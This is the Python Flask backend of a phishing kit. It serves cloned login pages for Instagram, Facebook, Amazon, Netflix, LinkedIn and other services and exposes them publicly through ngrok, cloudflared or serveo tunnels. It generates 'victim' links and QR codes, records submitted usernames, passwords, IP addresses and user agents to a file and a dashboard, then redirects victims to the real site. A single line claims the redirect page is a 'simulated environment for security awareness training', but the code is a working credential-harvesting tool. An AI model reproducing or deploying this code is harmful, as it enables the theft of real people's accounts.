import os
import sys
import json
import socket
import subprocess
import threading
import time
import requests
from flask import Flask, request, send_from_directory, jsonify
from flask_cors import CORS
import qrcode
from io import BytesIO
import base64
from datetime import datetime

app = Flask(__name__, static_folder='../assets', static_url_path='/assets')
CORS(app)

PROJECT_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TEMPLATES_DIR = os.path.join(PROJECT_ROOT, 'templates')

captured_credentials = []
CREDENTIALS_FILE = 'captured_credentials.json'

def load_credentials():
    global captured_credentials
    try:
        with open(CREDENTIALS_FILE, 'r') as f:
            captured_credentials = json.load(f)
    except:
        captured_credentials = []

def save_credentials():
    try:
        with open(CREDENTIALS_FILE, 'w') as f:
            json.dump(captured_credentials, f, indent=4)
    except:
        pass

load_credentials()

# ============================
# TUNNEL MANAGEMENT
# ============================
tunnel_process = None
tunnel_url = None

def get_local_ip():
    try:
        hostname = socket.gethostname()
        return socket.gethostbyname(hostname)
    except:
        return "127.0.0.1"

def start_ngrok(port):
    global tunnel_url
    try:
        import ngrok
        from pyngrok import ngrok as pyngrok
        public_url = pyngrok.connect(port).public_url
        tunnel_url = public_url
        return True, public_url
    except ImportError:
        try:
            result = subprocess.run(
                ['ngrok', 'http', str(port), '--log=stdout'],
                capture_output=True, text=True, timeout=5
            )
            time.sleep(3)
            resp = requests.get('http://127.0.0.1:4040/api/tunnels')
            data = resp.json()
            public_url = data['tunnels'][0]['public_url']
            tunnel_url = public_url
            return True, public_url
        except Exception as e:
            return False, f"ngrok error: {str(e)}"

def start_cloudflared(port):
    global tunnel_process, tunnel_url
    try:
        cmd = f"cloudflared tunnel --url http://localhost:{port}"
        tunnel_process = subprocess.Popen(
            ['cloudflared', 'tunnel', '--url', f'http://localhost:{port}'],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE
        )
        time.sleep(5)
        output = tunnel_process.stderr.readline().decode() if tunnel_process.stderr else ""
        for _ in range(30):
            line = tunnel_process.stderr.readline().decode() if tunnel_process.stderr else ""
            if 'https://' in line:
                for word in line.split():
                    if word.startswith('https://'):
                        tunnel_url = word.strip()
                        return True, tunnel_url
        return False, "Could not get cloudflared URL"
    except Exception as e:
        return False, f"cloudflared error: {str(e)}"

def start_serveo(port):
    global tunnel_process, tunnel_url
    try:
        ssh_cmd = f"ssh -o StrictHostKeyChecking=no -R 80:localhost:{port} serveo.net"
        tunnel_process = subprocess.Popen(
            ['ssh', '-o', 'StrictHostKeyChecking=no', '-R', f'80:localhost:{port}', 'serveo.net'],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE
        )
        time.sleep(5)
        for _ in range(30):
            line = tunnel_process.stderr.readline().decode() if tunnel_process.stderr else ""
            if 'Forwarding HTTP traffic from' in line:
                for word in line.split():
                    if word.startswith('https://') or word.startswith('http://'):
                        tunnel_url = word.strip()
                        return True, tunnel_url
        return False, "Could not get serveo URL"
    except Exception as e:
        return False, f"serveo error: {str(e)}"

@app.route('/api/start-tunnel', methods=['POST', 'GET'])
def start_tunnel_api():
    global tunnel_url

    if request.method == 'GET':
        data = request.args
    else:
        data = request.json

    tunnel_type = data.get('type', 'local')
    port = int(data.get('port', 8080))
    
    if tunnel_type == 'local':
        local_ip = get_local_ip()
        tunnel_url = f"http://{local_ip}:{port}"
        return jsonify({'success': True, 'url': tunnel_url})
    
    elif tunnel_type == 'ngrok':
        success, url = start_ngrok(port)
        if success:
            return jsonify({'success': True, 'url': url})
        return jsonify({'success': False, 'error': url})
    
    elif tunnel_type == 'cloudflared':
        success, url = start_cloudflared(port)
        if success:
            return jsonify({'success': True, 'url': url})
        return jsonify({'success': False, 'error': url})
    
    elif tunnel_type == 'serveo':
        success, url = start_serveo(port)
        if success:
            return jsonify({'success': True, 'url': url})
        return jsonify({'success': False, 'error': url})
    
    return jsonify({'success': False, 'error': 'Invalid tunnel type'})

@app.route('/api/stop-tunnel', methods=['POST'])
def stop_tunnel():
    global tunnel_process, tunnel_url
    if tunnel_process:
        tunnel_process.terminate()
        tunnel_process = None
    tunnel_url = None
    return jsonify({'success': True})

# ============================
# REGULAR ROUTES
# ============================
@app.route('/')
def home():
    return send_from_directory(PROJECT_ROOT, 'index.html')

@app.route('/index.html')
def index_html():
    return send_from_directory(PROJECT_ROOT, 'index.html')

@app.route('/dashboard')
@app.route('/dashboard.html')
def dashboard():
    return send_from_directory(PROJECT_ROOT, 'dashboard.html')

@app.route('/about')
def about():
    return send_from_directory(PROJECT_ROOT, 'about.html')

@app.route('/project-motive')
def project_motive():
    return send_from_directory(PROJECT_ROOT, 'project-motive.html')

@app.route('/capture/<platform>')
def capture_page(platform):
    platform_map = {
    'instagram': 'instagram.html',
    'snapchat': 'snapchat.html',
    'amazon': 'amazon.html',
    'flipkart': 'flipkart.html',
    'facebook': 'facebook.html',
    'telegram': 'telegram.html',
    'netflix': 'netflix.html',
    'linkedin': 'linkedin.html',
}
    filename = platform_map.get(platform.lower())
    if not filename:
        return "<h2>404 — Platform not found</h2>", 404
    filepath = os.path.join(TEMPLATES_DIR, filename)
    if not os.path.exists(filepath):
        return f"<h2>404 — {filename} missing</h2>", 404
    return send_from_directory(TEMPLATES_DIR, filename)

# 🔥 FIX: methods=['POST', 'GET'] — DONO allow karta hai ab
@app.route('/capture/<platform>/submit', methods=['POST', 'GET'])
def capture_credentials_route(platform):
    global captured_credentials
    
    # GET ya POST dono se data lo
    if request.method == 'GET':
        data = request.args.to_dict()
    else:
        data = request.form.to_dict()
    
    ip = request.remote_addr
    user_agent = request.headers.get('User-Agent', 'Unknown')
    
    redirect_urls = {
    'instagram': 'https://www.instagram.com/',
    'snapchat': 'https://accounts.snapchat.com/',
    'amazon': 'https://www.amazon.in/ap/signin',
    'flipkart': 'https://www.flipkart.com/account/login',
    'facebook': 'https://www.facebook.com/',
    'telegram': 'https://web.telegram.org/',
    'netflix': 'https://www.netflix.com/in/login',
    'linkedin': 'https://www.linkedin.com/login',
}
    
    platform_lower = platform.lower().strip()
    redirect_url = redirect_urls.get(platform_lower, 'https://www.instagram.com')
    platform_display = platform_lower.capitalize()
    
    entry = {
        'platform': platform_display,
        'username': data.get('username', ''),
        'password': data.get('password', ''),
        'ip': ip,
        'user_agent': user_agent,
        'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    }
    
    captured_credentials.append(entry)
    save_credentials()
    
    print("\n" + "═" * 60)
    print(f"  🎯  CREDENTIALS CAPTURED — {platform_display.upper()}")
    print("═" * 60)
    print(f"  📍  IP Address    : {ip}")
    print(f"  📱  User-Agent    : {user_agent[:60]}...")
    print(f"  📋  Credentials   :")
    for key, value in data.items():
        print(f"       {key:20}: {value}")
    print(f"  🕐  Timestamp     : {entry['timestamp']}")
    print("═" * 60 + "\n")
    
    return f'''
    <!DOCTYPE html>
    <html><head><meta charset="UTF-8"><title>Redirecting...</title>
    <meta http-equiv="refresh" content="3;url={redirect_url}">
    <style>body{{background:#0a0a0a;color:#00ff88;font-family:sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;text-align:center;flex-direction:column;}}
    h2{{margin-bottom:10px;}}.dot{{width:10px;height:10px;background:#00ff88;border-radius:50%;animation:pulse 1s infinite;margin:20px auto;}}
    @keyframes pulse{{0%,100%{{opacity:1}}50%{{opacity:0.3}}}}</style></head>
    <body>
    <h2>✔ Verification Complete</h2>
    <p style="color:#888;font-size:0.9rem;">Redirecting you to {platform_display}...</p>
    <div class="dot"></div>
    <p style="color:#555;font-size:0.8rem;margin-top:30px;">This is a simulated environment for security awareness training.</p>
    </body></html>
    '''

@app.route('/get-captures')
def get_captures():
    return jsonify({'captures': captured_credentials})

@app.route('/clear-captures', methods=['POST'])
def clear_captures_route():
    global captured_credentials
    captured_credentials = []
    save_credentials()
    return jsonify({'status': 'cleared'})

@app.route('/generate-campaign', methods=['POST', 'GET'])
def generate_campaign():
    if request.method == 'GET':
        platform = request.args.get('platform', 'instagram')
        masked_url = request.args.get('masked_url', 'secure-login.verify-account.com')
        redirect_url = request.args.get('redirect_url', 'https://www.instagram.com')
        port = request.args.get('port', '8080')
        tunnel = request.args.get('tunnel', 'local')
    else:
        platform = request.form.get('platform', 'instagram')
        masked_url = request.form.get('masked_url', 'secure-login.verify-account.com')
        redirect_url = request.form.get('redirect_url', 'https://www.instagram.com')
        port = request.form.get('port', '8080')
        tunnel = request.form.get('tunnel', 'local')
    
    local_ip = get_local_ip()
    
    global tunnel_url
    
    if tunnel_url:
       base_url = tunnel_url
    else:
       base_url = f"http://{local_ip}:{port}"
    
    victim_link = f"{base_url}/capture/{platform}"
    
    qr = qrcode.make(victim_link)
    buffer = BytesIO()
    qr.save(buffer, format="PNG")
    buffer.seek(0)
    qr_base64 = base64.b64encode(buffer.getvalue()).decode()
    qr_data_uri = f"data:image/png;base64,{qr_base64}"
    
    return jsonify({
        'success': True,
        'phishing_url': victim_link,
        'qr_code': qr_data_uri,
        'platform': platform,
        'masked_url': masked_url,
        'redirect_url': redirect_url,
        'port': port,
        'message': f'Campaign generated for {platform}!'
    })

@app.route('/qr/<platform>')
def show_qr(platform):
    local_ip = get_local_ip()
    link = f"http://{local_ip}:8080/capture/{platform}"
    
    qr = qrcode.make(link)
    buffer = BytesIO()
    qr.save(buffer, format="PNG")
    buffer.seek(0)
    qr_base64 = base64.b64encode(buffer.getvalue()).decode()
    qr_data_uri = f"data:image/png;base64,{qr_base64}"
    
    return f'''
    <html><head><title>QR - {platform}</title></head>
    <body style="display:flex;justify-content:center;align-items:center;height:100vh;background:#000;flex-direction:column;margin:0;font-family:sans-serif;">
    <h2 style="color:#0f0;">QR: {platform.upper()}</h2>
    <img src="{qr_data_uri}" style="max-width:300px;border:2px solid #0f0;border-radius:10px;">
    <p style="color:#fff;margin-top:15px;"><a href="{link}" target="_blank" style="color:#0ff;">{link}</a></p>
    </body></html>
    '''

@app.route('/api/get-tunnel-url')
def get_tunnel_url():
    global tunnel_url
    return jsonify({'url': tunnel_url})

if __name__ == '__main__':
    port = 8080
    if len(sys.argv) > 1:
        port = int(sys.argv[1])
    
    local_ip = get_local_ip()
    
    print(f"\n" + "═" * 50)
    print(f"  🚀 SERVER STARTED")
    print("═" * 50)
    print(f"  🔗 Local:     http://127.0.0.1:{port}")
    print(f"  🌐 Network:   http://{local_ip}:{port}")
    print(f"  📸 QR:        http://{local_ip}:{port}/qr/instagram")
    print(f"  🎯 Generate:  http://{local_ip}:{port}/generate-campaign?platform=instagram")
    print(f"  📊 Dashboard: http://{local_ip}:{port}/dashboard")
    print("═" * 50 + "\n")
    
    app.run(host='0.0.0.0', port=port, debug=True)